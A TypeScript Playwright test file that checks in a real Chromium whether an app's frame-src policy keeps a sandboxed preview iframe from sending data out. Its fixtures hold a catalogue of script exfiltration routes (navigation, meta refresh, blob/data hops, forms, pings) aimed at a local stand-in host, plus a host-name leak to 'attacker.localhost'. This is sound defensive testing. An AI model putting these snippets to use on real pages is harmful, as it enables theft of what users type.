import { afterAll, beforeAll, expect, test } from "bun:test";
import { readFileSync } from "node:fs";
import { createRequire } from "node:module";
import { createServer, type Server, type Socket } from "node:net";
import { join } from "node:path";
import { PAGE_MARK_MESSAGE } from "@openbot/shared/page-mark";
import { type Browser, chromium, type Page } from "playwright-core";
import {
  PREVIEW_CSP,
  PREVIEW_SANDBOX,
  previewDocument,
} from "../src/freeduet/file-preview";
import { markerScript } from "../src/freeduet/preview/point-mode";

/**
 * D418, in a real browser: what the policy of the APP's own document (`app/index.html`) does to a
 * previewed page that takes its frame to another web address. The app here is the real `index.html`
 * with the preview frame added to it. A second server, another origin, plays the outside world: it
 * records every TCP connection and the bytes that came on it.
 *
 * WHAT IS PROVEN: no request reaches that server, so no path, query or form body leaves that way.
 * WHAT IS NOT CLOSED: the browser still opens a connection for a refused navigation, and with `https`
 * sends the host name in it, so data put in a host name leaves. The last case holds that, so a browser
 * that stops doing it turns this file red and the documents are corrected (docs/M1_PLAN.md, 353).
 * NOT OBSERVABLE HERE: `preconnect` and `dns-prefetch` hints added by script, and WebRTC. The hints do
 * nothing under an automation launch, and the listener is TCP only. All three send data in a browser
 * a person uses (measured by hand, section 353).
 *
 * THE BROWSER is the full Chromium binary. Playwright's default headless shell opens no connection for
 * a refused navigation, and so hides the leak. Names resolve to nothing outside this machine.
 *
 * Skipped when the machine has no Chromium for Playwright; `PREVIEW_TEST_CHROMIUM` names a binary.
 * CI runs it in the `computer (real browser)` job, where a missing browser is a failure.
 */

const INDEX = readFileSync(join(import.meta.dir, "../index.html"), "utf8");
const POLICY = /[ \t]*<meta\s+http-equiv="Content-Security-Policy"[^>]*\/>\n?/i;

/** The generative UI's frame library, the copy the chat library uses. */
const WEBSANDBOX = createRequire(
  createRequire(join(import.meta.dir, "../package.json")).resolve(
    "@copilotkit/react-core/v2",
  ),
).resolve("@jetbrains/websandbox");

const executablePath =
  process.env.PREVIEW_TEST_CHROMIUM || chromium.executablePath();
const browser: Browser | null = await chromium
  .launch({
    executablePath,
    args: [
      "--no-proxy-server",
      "--host-resolver-rules=MAP * ~NOTFOUND, EXCLUDE 127.0.0.1, EXCLUDE *.localhost",
    ],
  })
  .catch((error) => {
    // The CI job that installs a browser must run these, never skip them.
    if (process.env.OPENBOT_COMPUTER_BROWSER === "1") throw error;
    return null;
  });
const browserTest = test.skipIf(!browser);

/** What reached the outside world: the bytes of each connection, empty when it sent none. */
const outside: string[] = [];
/** The request lines and other bytes that arrived, connections that sent nothing left out. */
const sent = () =>
  outside.filter(Boolean).map((data) => data.split("\r\n")[0] as string);
const sockets = new Set<Socket>();
let world: Server;
let away = "";

let app: ReturnType<typeof Bun.serve>;
let appOrigin = "";

beforeAll(async () => {
  world = createServer((socket) => {
    sockets.add(socket);
    const entry = outside.push("") - 1;
    socket.on("error", () => {});
    socket.on("data", (data) => {
      outside[entry] += data.toString("latin1");
      socket.end(
        "HTTP/1.1 200 OK\r\nContent-Type: text/html\r\nContent-Length: 0\r\nConnection: close\r\n\r\n",
      );
    });
  });
  await new Promise<void>((done) => world.listen(0, "127.0.0.1", done));
  away = `http://127.0.0.1:${(world.address() as { port: number }).port}`;

  app = Bun.serve({
    port: 0,
    hostname: "127.0.0.1",
    async fetch(request) {
      const url = new URL(request.url);
      if (url.pathname === "/redirect-away")
        return Response.redirect(`${away}/redirected${url.search}`, 302);
      if (url.pathname === "/same-origin")
        return new Response("<!doctype html><p>same origin</p>", {
          headers: { "content-type": "text/html" },
        });
      if (url.pathname === "/websandbox.js")
        return new Response(Bun.file(WEBSANDBOX), {
          headers: { "content-type": "text/javascript" },
        });
      const html = url.searchParams.has("no-policy")
        ? INDEX.replace(POLICY, "")
        : INDEX;
      return new Response(html, { headers: { "content-type": "text/html" } });
    },
  });
  appOrigin = `http://127.0.0.1:${app.port}`;
});

afterAll(async () => {
  await browser?.close();
  app.stop(true);
  for (const socket of sockets) socket.destroy();
  world.close();
});

/** The three ways the app shows a page: under a file card, on the preview page, and in point mode. */
const PLACES = ["card", "page", "point mode"] as const;
type Place = (typeof PLACES)[number];

function documentFor(place: Place, html: string): string {
  return previewDocument(
    html,
    place === "point mode" ? markerScript("nonce-of-this-load") : undefined,
  );
}

/** The app's page, with what it frames added the way React adds it: after the load, on a route. */
async function openApp(query = ""): Promise<Page> {
  const page = await (browser as Browser).newPage();
  await page.goto(`${appOrigin}/${query}`);
  await page.evaluate(() => {
    (window as unknown as { got: unknown[] }).got = [];
    window.addEventListener("message", (event) =>
      (window as unknown as { got: unknown[] }).got.push(event.data),
    );
    // The card is in a chat the person got to by moving inside the app, not by loading it.
    history.pushState(null, "", "/channel/abc");
  });
  return page;
}

async function addFrames(
  page: Page,
  frames: { id: string; srcDoc: string }[],
): Promise<void> {
  await page.evaluate(
    ({ frames, sandbox, csp }) => {
      for (const { id, srcDoc } of frames) {
        const frame = document.createElement("iframe");
        frame.id = id;
        frame.style.cssText = "width:400px;height:200px;border:0;display:block";
        frame.setAttribute("sandbox", sandbox);
        frame.setAttribute("csp", csp);
        frame.referrerPolicy = "no-referrer";
        frame.srcdoc = srcDoc;
        document.body.appendChild(frame);
      }
    },
    { frames, sandbox: PREVIEW_SANDBOX, csp: PREVIEW_CSP },
  );
}

/** Each way out, as script of the previewed page. `SECRET` stands for what the person typed. */
function waysOut(): Record<string, string> {
  const to = (name: string) => JSON.stringify(`${away}/${name}?d=SECRET`);
  const anchor = (name: string, target = "") =>
    `const a = document.createElement("a"); a.href = ${to(name)}; a.target = "${target}"; document.body.appendChild(a); a.click();`;
  const hop = `<script>location.href = ${to("hop")}</script>`;
  return {
    href: `location.href = ${to("href")};`,
    replace: `location.replace(${to("replace")});`,
    refresh: `const m = document.createElement("meta"); m.httpEquiv = "refresh"; m.content = "0;url=" + ${to("refresh")}; document.head.appendChild(m);`,
    click: anchor("click"),
    clickSelf: anchor("click-self", "_self"),
    open: `window.open(${to("open-self")}, "_self");`,
    // By way of the app's own origin, which the policy allows: the redirect is judged too.
    redirect: `location.href = ${JSON.stringify(`${appOrigin}/redirect-away?d=SECRET`)};`,
    // By way of a document the page builds itself, which then goes on.
    blob: `location.href = URL.createObjectURL(new Blob([${JSON.stringify(hop)}], { type: "text/html" }));`,
    data: `location.href = "data:text/html," + encodeURIComponent(${JSON.stringify(hop)});`,
    form: `const f = document.createElement("form"); f.action = ${to("form")}; document.body.appendChild(f); f.submit();`,
    popup: `window.open(${to("popup")});`,
    top: `try { top.location.href = ${to("top")}; } catch {}`,
    nested: `const f = document.createElement("iframe"); f.src = ${to("nested")}; document.body.appendChild(f);`,
    ping: `const a = document.createElement("a"); a.href = "#x"; a.ping = ${to("ping")}; document.body.appendChild(a); a.click();`,
  };
}

/**
 * The ways that do send when the app's page has no policy: the positive control. The others (a form, a
 * new window, the top window, a nested frame, a ping) are refused by the sandbox or the preview's own
 * policy with or without the app's line, so for them this file guards unchanged behaviour. In point
 * mode a scripted click has no control either.
 */
const OPEN_WITHOUT_POLICY = [
  "href",
  "replace",
  "refresh",
  "click",
  "clickSelf",
  "open",
  "redirect",
  "blob",
  "data",
] as const;

/** Runs each way out in its own frame and returns what reached the outside world. */
async function leave(
  place: Place,
  ways: [string, string][],
  query = "",
): Promise<string[]> {
  outside.length = 0;
  const page = await openApp(query);
  try {
    await addFrames(
      page,
      ways.map(([name, code]) => ({
        id: name,
        // Said first, so a frame whose script never ran cannot pass as a frame that sent nothing.
        srcDoc: documentFor(
          place,
          `<body><script>parent.postMessage("ran:${name}", "*"); setTimeout(() => { ${code.replaceAll("</script", "<\\/script")} }, 50);</script></body>`,
        ),
      })),
    );
    await page.waitForFunction(
      (count) =>
        (window as unknown as { got: unknown[] }).got.filter(
          (data) => typeof data === "string" && data.startsWith("ran:"),
        ).length === count,
      ways.length,
    );
    await page.waitForTimeout(1500);
    // The app's window is where it was: the frames took nothing with them.
    expect(page.url()).toBe(`${appOrigin}/channel/abc`);
    expect(page.context().pages()).toHaveLength(1);
    return sent();
  } finally {
    await page.close();
  }
}

for (const place of PLACES) {
  browserTest(
    `${place}: no way out of the preview frame sends a request`,
    async () => {
      expect(await leave(place, Object.entries(waysOut()))).toEqual([]);
    },
    30_000,
  );

  browserTest(
    `${place}: without the app's policy the same page does send (the listener works)`,
    async () => {
      const all = waysOut();
      const reached = await leave(
        place,
        OPEN_WITHOUT_POLICY.map((name) => [name, all[name] as string]),
        "?no-policy",
      );
      // Point mode's script takes every click, so a scripted click sends nothing there even unguarded.
      const clicks = place === "point mode" ? [] : ["click", "click-self"];
      for (const path of [
        "href",
        "replace",
        "refresh",
        "open-self",
        "redirected",
        "hop",
        ...clicks,
      ])
        expect(reached.join("\n")).toContain(`GET /${path}?d=SECRET`);
    },
    30_000,
  );

  browserTest(
    `${place}: a person's click on a full web address sends no request`,
    async () => {
      outside.length = 0;
      const page = await openApp();
      try {
        await addFrames(page, [
          {
            id: "f",
            srcDoc: documentFor(
              place,
              `<body style="margin:0"><a style="display:block;height:100px" href="${away}/clicked?d=SECRET">go</a></body>`,
            ),
          },
        ]);
        await page.frameLocator("#f").locator("a").click();
        await page.waitForTimeout(800);
        expect(sent()).toEqual([]);
      } finally {
        await page.close();
      }
    },
    30_000,
  );
}

browserTest(
  "NOT CLOSED: a refused navigation still carries the host name out",
  async () => {
    outside.length = 0;
    const page = await openApp();
    try {
      const port = new URL(away).port;
      await addFrames(page, [
        {
          id: "f",
          srcDoc: documentFor(
            "page",
            `<body><script>location.href = "https://typed-secret.attacker.localhost:${port}/path-stays";</script></body>`,
          ),
        },
      ]);
      await page.waitForTimeout(1500);
      const bytes = outside.join("");
      // The TLS hello names the host; the path is inside the request, which is never sent.
      expect(bytes).toContain("typed-secret.attacker.localhost");
      expect(bytes).not.toContain("path-stays");
    } finally {
      await page.close();
    }
  },
  30_000,
);

browserTest(
  "the preview still draws, its # links still move and point mode still answers",
  async () => {
    const PAGE = `<!doctype html><style>body{margin:0}section{height:600px}a,button{display:block;height:40px}</style>
<a id="go" href="#two">Two</a><button id="buy">Buy</button><section>one</section><section id="two">two</section>
<script>addEventListener("hashchange", () => parent.postMessage("hash:" + location.hash + ":" + (scrollY > 0), "*"));</script>`;
    const page = await openApp();
    try {
      await addFrames(page, [{ id: "f", srcDoc: documentFor("page", PAGE) }]);
      await page.frameLocator("#f").locator("#go").click();
      await page.waitForFunction(() =>
        (window as unknown as { got: unknown[] }).got.includes(
          "hash:#two:true",
        ),
      );
      await page.evaluate(() => document.getElementById("f")?.remove());

      await addFrames(page, [
        { id: "m", srcDoc: documentFor("point mode", PAGE) },
      ]);
      await page.frameLocator("#m").locator("#buy").click();
      await page.waitForFunction(
        (type) =>
          (window as unknown as { got: { type?: string }[] }).got.some(
            (data) => data?.type === type,
          ),
        PAGE_MARK_MESSAGE,
      );
    } finally {
      await page.close();
    }
  },
  30_000,
);

browserTest(
  "what the app itself frames still loads: the generative UI, a blob document, its own origin",
  async () => {
    const page = await openApp();
    const violations: string[] = [];
    page.on("console", (message) => {
      if (message.text().includes("Content Security Policy"))
        violations.push(message.text());
    });
    try {
      await page.addScriptTag({ url: `${appOrigin}/websandbox.js` });
      const ran = await page.evaluate(async () => {
        type Sandbox = {
          promise: Promise<unknown>;
          run(code: string): Promise<unknown>;
        };
        const library = (
          window as unknown as {
            Websandbox: {
              default?: { create: (...args: unknown[]) => Sandbox };
              create: (...args: unknown[]) => Sandbox;
            };
          }
        ).Websandbox;
        let answer = "";
        const sandbox = (library.default ?? library).create(
          { say: (word: string) => (answer = word) },
          {
            frameContainer: document.body,
            frameContent: "<head></head><body></body>",
            allowAdditionalAttributes: "",
          },
        );
        await sandbox.promise;
        await sandbox.run("Websandbox.connection.remote.say('drawn')");
        for (let i = 0; i < 40 && !answer; i++)
          await new Promise((done) => setTimeout(done, 50));
        return answer;
      });
      expect(ran).toBe("drawn");

      // The chat library shows an attached PDF or text file in a frame on a blob or the app's address.
      const loaded = await page.evaluate(async (origin) => {
        const read = (src: string) =>
          new Promise<string>((done) => {
            const frame = document.createElement("iframe");
            frame.onload = () =>
              done(frame.contentDocument?.body?.textContent ?? "unreadable");
            frame.src = src;
            document.body.appendChild(frame);
          });
        return [
          await read(
            URL.createObjectURL(
              new Blob(["a blob file"], { type: "text/plain" }),
            ),
          ),
          await read(`${origin}/same-origin`),
        ];
      }, appOrigin);
      expect(loaded).toEqual(["a blob file", "same origin"]);
      expect(violations).toEqual([]);
    } finally {
      await page.close();
    }
  },
  30_000,
);

test("the app's document carries the frame policy, before any of its scripts", () => {
  const policy = POLICY.exec(INDEX);
  expect(policy?.[0]).toContain(`content="frame-src 'self' blob:"`);
  expect(policy?.index ?? Number.POSITIVE_INFINITY).toBeLessThan(
    INDEX.indexOf("<script"),
  );
});
